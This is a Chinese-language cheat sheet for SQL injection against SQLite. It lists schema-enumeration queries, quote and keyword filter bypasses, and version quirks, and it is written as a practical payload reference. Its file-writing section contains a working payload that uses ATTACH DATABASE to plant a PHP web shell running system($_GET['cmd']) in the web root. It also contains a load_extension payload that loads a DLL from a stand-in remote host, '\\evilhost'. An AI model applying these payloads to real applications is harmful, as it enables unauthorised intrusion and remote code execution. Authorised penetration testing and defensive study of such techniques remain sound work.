SQLite3 注入速查
========================================

这一页解决什么问题
----------------------------------------
SQLite 是嵌入式库，没有账号体系、没有网络、没有权限分级，所以"提权"这一组在它身上不成立；反过来，它把"文件"当数据库，只要注入点能 ``ATTACH``，就等价于能往任意路径写文件。什么时候查：确认后端是 SQLite（``sqlite_version()`` 有回显，或报错里出现 ``SQLite3::``），要判断能不能落文件的时候。

每类的判据
----------------------------------------
- 取信息：能 ``SELECT``；``sqlite_master`` 可读，这是唯一的结构来源。
- 读文件：不能直接读。SQLite 没有文件读取函数，只能靠应用层功能。
- 写文件：能 ``ATTACH DATABASE`` 且目标目录可写，这是 SQLite 唯一的落地方式。
- 提权：无角色概念。落文件成功就等于拿到与 Web 进程同权限的执行能力。
- 绕过：引号或关键字被挡，用 ``char`` 与十六进制字面量替换。
- 版本差异：``load_extension`` 与 ``ATTACH`` 的行为在 3.x 各小版本间有差别。

取信息
----------------------------------------
- ``select sqlite_version()`` 版本号；所有版本，第一句永远跑这个。
- ``select name,sql from sqlite_master`` 全部表、索引、视图的建表语句；所有版本，一句就能看到整库结构。
- ``select sql from sqlite_master where type='table' and name='users'`` 只看某张表的 DDL；所有版本。
- ``select tbl_name from sqlite_master where type='table'`` 只要表名，回显窄时用；所有版本。
- ``pragma table_info(users)`` 列名与类型，比读 DDL 更快；所有版本。
- ``pragma database_list`` 当前挂载的数据库文件与路径；所有版本，判断能不能追加新库。
- ``select * from sqlite_temp_master`` 临时表结构，应用用临时表时会泄露逻辑；所有版本。
- ``select group_concat(name) from sqlite_master`` 把表名压成一行；所有版本，注意没有 ``group_concat`` 的极老版本改用递归。

读写文件与落地
----------------------------------------
SQLite 没有 ``load_file``。读文件只能靠应用自身功能；写文件靠 ``ATTACH`` 建一个新库，把内容塞进表里，库文件本身就是写出的文件。

::

    ATTACH DATABASE '/var/www/html/lol.php' AS lol;
    CREATE TABLE lol.pwn (dataz text);
    INSERT INTO lol.pwn (dataz) VALUES ('<?system($_GET["cmd"]); ?>');--

- ``ATTACH DATABASE`` 目标必须是绝对路径且 Web 进程可写；库文件开头会带 SQLite 文件头，PHP 仍会按文本解析并执行 ``<?`` 之后的内容。
- 若目标文件已存在且不是 SQLite 库，``ATTACH`` 会报 ``file is not a database``，换路径或先删。
- ``load_extension`` 加载外部动态库执行代码；需要服务端用 ``enable_load_extension`` 打开，默认关闭。

::

    UNION SELECT 1,load_extension('\\evilhost\evil.dll','E');--

上例是 Windows 下从 UNC 路径加载 dll 的写法，``E`` 是入口函数名；Linux 下换成 ``/tmp/evil.so``。

绕过
----------------------------------------
- ``--`` 行注释与 ``/**/`` 块注释；所有版本。
- 注释后面必须跟空格或直接换行，否则在部分驱动里不生效。
- ``char(65,66)`` 得 ``AB``，``X'414243'`` 也是 ``ABC``；引号被挡时用这两种造字符串。
- ``||`` 拼接字符串，``'a'||'b'`` 得 ``ab``；``+`` 在 SQLite 里是算术加，别混用。
- 无 ``information_schema``，任何"查元数据"的通用 payload 都会失败，必须换 ``sqlite_master``。

版本差异
----------------------------------------
- 3.8.0 之前 ``load_extension`` 的两参数形式不可用，只能靠 ``sqlite3_load_extension``。
- 3.33 起 ``sqlite_schema`` 是 ``sqlite_master`` 的别名，两个名字都能用；更早只认 ``sqlite_master``。
- 3.26 起 ``pragma function_list`` 可列全部可用函数，判断能不能用某个函数时很有用。
- 只读打开（``mode=ro``）或 ``SQLITE_OPEN_READONLY`` 打开的库，``ATTACH`` 写入会直接失败。

最小自检
----------------------------------------
``select sqlite_version()`` 与 ``select name from sqlite_master limit 3`` 两条一起跑：前者失败说明注入点不通，后者失败通常是应用用了只读连接或库被加密（SQLCipher）。两条都通，再试 ``pragma database_list`` 看路径，决定 ``ATTACH`` 往哪写。

参考链接
----------------------------------------
- `SQLite: ATTACH DATABASE <https://www.sqlite.org/lang_attach.html>`_
- `SQLite: 运行期加载扩展 <https://www.sqlite.org/c3ref/load_extension.html>`_
- `PayloadsAllTheThings: SQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_